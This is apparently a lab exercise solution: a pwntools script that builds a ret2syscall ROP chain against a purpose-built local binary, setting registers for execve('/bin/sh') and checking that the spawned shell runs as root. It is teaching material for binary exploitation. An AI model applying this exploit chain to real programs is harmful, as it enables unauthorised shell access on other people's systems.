#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2syscall —— 实验 2A 第 3 题
目标：没有 system()，但 data 段有 "/bin/sh"。用 gadget 把 execve 的参数摆好，
      再跳 int 0x80 触发系统调用：
          eax = 11 (execve)   ebx = &"/bin/sh"   ecx = 0   edx = 0
运行：python3 ret2syscall.py [-i]
"""
import os
import sys
from pwn import *

HERE = os.path.dirname(os.path.abspath(__file__))
TARGET = os.path.normpath(os.path.join(HERE, '..', 'targets', 'ret2syscall'))

context(log_level='info', arch='i386', os='linux')
elf = ELF(TARGET, checksec=False)

OFFSET = 108

def find_gadget(asm_code):
    """在二进制里搜机器码，返回第一个匹配地址（等价于 ROPgadget 的搜索结果）"""
    return next(elf.search(asm(asm_code)))

def main():
    sh      = elf.symbols['sh']
    pop_eax = find_gadget('pop eax; ret')
    pop_ebx = find_gadget('pop ebx; ret')
    pop_ecx = find_gadget('pop ecx; ret')
    pop_edx = find_gadget('pop edx; ret')
    int80   = find_gadget('int 0x80')

    log.info('sh      = %#x', sh)
    log.info('pop eax = %#x', pop_eax)
    log.info('pop ebx = %#x', pop_ebx)
    log.info('pop ecx = %#x', pop_ecx)
    log.info('pop edx = %#x', pop_edx)
    log.info('int 0x80= %#x', int80)

    p = process(TARGET)
    p.recvuntil(b'challenge!\n')

    payload = flat(
        b'A' * OFFSET,
        pop_edx, 0,          # edx = 0
        pop_ecx, 0,          # ecx = 0
        pop_ebx, sh,         # ebx = "/bin/sh"
        pop_eax, 0xb,        # eax = 11 -> execve
        int80,               # 触发系统调用
    )
    p.sendline(payload)

    if '-i' in sys.argv:
        p.interactive()
        return

    sleep(0.3)   # 等 shell 起来：gets 会预读 stdin，立刻发命令可能被吞掉
    p.sendline(b'echo PWNED_ret2syscall; id; echo DONE_ret2syscall')
    out = p.recvuntil(b'DONE_ret2syscall', timeout=5)
    print(out.decode('utf-8', 'replace').strip())
    assert b'uid=0' in out
    log.success('ret2syscall 利用成功')

if __name__ == '__main__':
    main()
